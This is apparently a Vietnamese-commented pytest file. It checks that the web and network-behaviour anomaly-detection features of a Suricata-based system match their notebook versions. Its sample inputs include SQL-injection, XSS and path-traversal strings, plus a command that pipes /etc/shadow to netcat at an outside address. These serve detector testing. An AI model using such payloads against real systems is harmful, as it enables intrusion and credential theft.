"""Kiểm thử tính khớp giữa notebook và chương trình trực tuyến.

behavior.py và web.py định nghĩa lại phần trích chọn đặc trưng bên trong _build_behavior() và _build_web() để chạy độc lập
trên Suricata_IDS. Các phép thử dưới đây lấy đúng mã nguồn của những hàm lồng đó (qua cây cú pháp, không sửa tệp) rồi so kết
quả với behavior_features.py và web_features.py trên cùng đầu vào: nếu hai bên lệch nhau, số liệu của notebook không còn
đại diện cho hệ thống đang chạy."""
import ast
import collections
import html
import math
import os
import re
from urllib.parse import parse_qsl, unquote_plus, urlsplit

import numpy as np
import pandas as pd
import pytest

import behavior_features as bf
import web_features as w
from conftest import ANOMALY


def _ham_long(tep, ham_ngoai, ten_ham):
    """Biên dịch các phép gán và các hàm lồng có tên trong ten_ham của ham_ngoai trong tệp tep; trả không gian tên."""
    cay = ast.parse(open(os.path.join(ANOMALY, tep), encoding="utf-8").read())
    ngoai = next(n for n in cay.body if isinstance(n, ast.FunctionDef) and n.name == ham_ngoai)
    ns = {"re": re, "math": math, "collections": collections, "html": html, "np": np, "os": os,
          "parse_qsl": parse_qsl, "unquote_plus": unquote_plus, "urlsplit": urlsplit}
    for n in ngoai.body:
        if isinstance(n, ast.Assign):
            try:
                exec(compile(ast.Module(body=[n], type_ignores=[]), tep, "exec"), ns)
            except Exception:
                pass                                   # phép gán phụ thuộc trạng thái lúc chạy: không cần cho phép so
    for n in ngoai.body:
        if isinstance(n, ast.FunctionDef) and n.name in ten_ham:
            exec(compile(ast.Module(body=[n], type_ignores=[]), tep, "exec"), ns)
    return ns


@pytest.fixture(scope="module")
def web_rt():
    return _ham_long("web.py", "_build_web", {"_entropy", "_max_run_symbol", "feature_vector", "decode_once",
                                              "is_plain_path", "la_url_hop_le", "expand_value", "doan_ma"})


@pytest.fixture(scope="module")
def hv_rt():
    return _ham_long("behavior.py", "_build_behavior", {"_cv", "_peak_per_min", "feature_vector", "svc_key",
                                                         "rarity_of"})


MAU_WEB = ["", "abc", "Nguyễn Văn A", "12345", "' OR 1=1--", "1 UNION SELECT user,pass FROM users",
           "<script>alert(document.cookie)</script>", "<img src=x onerror=alert(1)>", "../../../../etc/passwd",
           "..%2f..%2fetc%2fpasswd", "a;cat /etc/shadow|nc 10.0.0.1 4444", "$(id)", "`whoami`", "C:\\Windows\\win.ini",
           "http://a.example.com/p?x=1&y=%3Cb%3E", "https://a.example.com/#frag", "/wp/index.php",
           "sleep(5)#", "%27%20or%20%271%27%3D%271", "Xin chào, đây là bình luận bình thường!"]


# ---- Web-App IF ----
def test_cung_bo_dac_trung_web(web_rt):
    assert web_rt["FEATS"] == w.FEATS
    assert web_rt["_KW"].pattern == w._KW.pattern
    assert web_rt["_TAG"].pattern == w.TAG_PATTERN
    assert web_rt["FREE_FIELDS"] == w.FREE_FIELDS


@pytest.mark.parametrize("s", MAU_WEB)
def test_vector_dac_trung_web_trung_notebook(web_rt, s):
    assert web_rt["feature_vector"](s) == pytest.approx(w.feature_vector(s), abs=1e-12)


@pytest.mark.parametrize("s", MAU_WEB)
def test_tach_don_vi_trung_notebook(web_rt, s):
    da_biet = ["/wp/index.php"]
    assert web_rt["expand_value"](s, da_biet) == w.expand_value(s, da_biet)


@pytest.mark.parametrize("s", MAU_WEB + ["xin chào ; cat /etc/passwd và ../../a anh/chị 22/02/2026 ~/.ssh/id_rsa"])
def test_doan_ma_trung_notebook(web_rt, s):
    da_biet = ["/wp/index.php"]
    assert web_rt["doan_ma"](s, da_biet) == w.doan_ma(s, da_biet)


@pytest.mark.parametrize("s", ["<b>đậm</b> và <i>nghiêng</i>", "<script>x</script>", '<a href="http://a.vn">x</a>',
                               '<a href="javascript:alert(1)">x</a>', "<b onclick=x>y</b>", "a < b > c"])
def test_bo_the_duoc_phep_trung_notebook(s):
    import web
    assert web.bo_the_duoc_phep(s, w.ALLOWED_TAGS, w.ALLOWED_PROTOCOLS) == w.bo_the_duoc_phep(s)


# ---- Behavior-IF ----
def test_cung_bo_dai_luong_hanh_vi():
    goc = ast.parse(open(os.path.join(ANOMALY, "behavior.py"), encoding="utf-8").read())
    ngoai = next(n for n in goc.body if isinstance(n, ast.FunctionDef) and n.name == "_build_behavior")
    feats = next(ast.literal_eval(n.value) for n in ngoai.body
                 if isinstance(n, ast.Assign) and getattr(n.targets[0], "id", "") == "FEATS")
    assert feats == bf.FEATS


def test_do_hiem_va_khoa_dich_vu_trung_notebook(hv_rt):
    dem, tong = {"in|ext|TCP|80": 120, "out|ext|UDP|53": 7}, 500
    for k in ("in|ext|TCP|80", "out|ext|UDP|53", "in|ext|TCP|22"):
        assert hv_rt["rarity_of"](k, dem, tong) == bf.rarity_of(k, dem, tong)
    d = pd.DataFrame({"direction": ["in"], "peer_zone": ["ext"], "proto": ["tcp"], "dport": [22]})
    assert hv_rt["svc_key"]("in", "ext", "tcp", 22) == bf.svc_keys(d)[0]


def _luong(ky_hieu):
    """Các luồng của một cặp máy trong một cửa sổ 30 giây; ky_hieu chọn kiểu hành vi."""
    rng = np.random.default_rng(len(ky_hieu))
    t0 = pd.Timestamp("2026-11-01T08:00:00Z")
    n = {"brute": 12, "scan": 25, "web": 6}[ky_hieu]
    start = np.sort(rng.uniform(0, 29, n))
    dur = rng.uniform(0.01, 3, n)
    dport = {"brute": np.full(n, 22), "scan": rng.choice(np.arange(20, 1024), n, replace=False),
             "web": np.full(n, 80)}[ky_hieu]
    return pd.DataFrame({
        "start": [(t0 + pd.Timedelta(seconds=float(s))).isoformat() for s in start],
        "end": [(t0 + pd.Timedelta(seconds=float(s + d))).isoformat() for s, d in zip(start, dur)],
        "src": "203.0.113.5", "dst": "192.168.10.10", "dport": dport, "proto": "TCP",
        "bytes_toserver": rng.integers(60, 3000, n), "bytes_toclient": rng.integers(0, 5000, n),
        "tcp_state": rng.choice(["established", "closed", "syn_sent"], n), "direction": "in", "peer_zone": "ext"})


@pytest.mark.parametrize("ky_hieu", ["brute", "scan", "web"])
def test_vector_dac_trung_hanh_vi_trung_notebook(hv_rt, ky_hieu):
    d = _luong(ky_hieu)
    dem, tong = {"in|ext|TCP|80": 400}, 1000
    W = bf.windows_nhanh(d, dem, tong, win_min=0.5, hop_min=0.25)
    nb = W[(W["off"] == 0)][bf.FEATS].to_numpy(float)
    assert len(nb) == 1                                # cả lượt nằm trọn trong một cửa sổ của lưới không lệch
    st, en = bf.epoch(d["start"]), bf.epoch(d["end"])
    rar = bf.rar_of(d, dem, tong)
    rt = hv_rt["feature_vector"](st, d["bytes_toserver"].to_numpy(float), d["bytes_toclient"].to_numpy(float),
                                 np.clip(en - st, 0, None), d["dport"].to_numpy(),
                                 d["tcp_state"].isin(bf.INCOMPLETE).to_numpy(float), rar)
    assert np.allclose(rt, nb[0], rtol=1e-9, atol=1e-9)
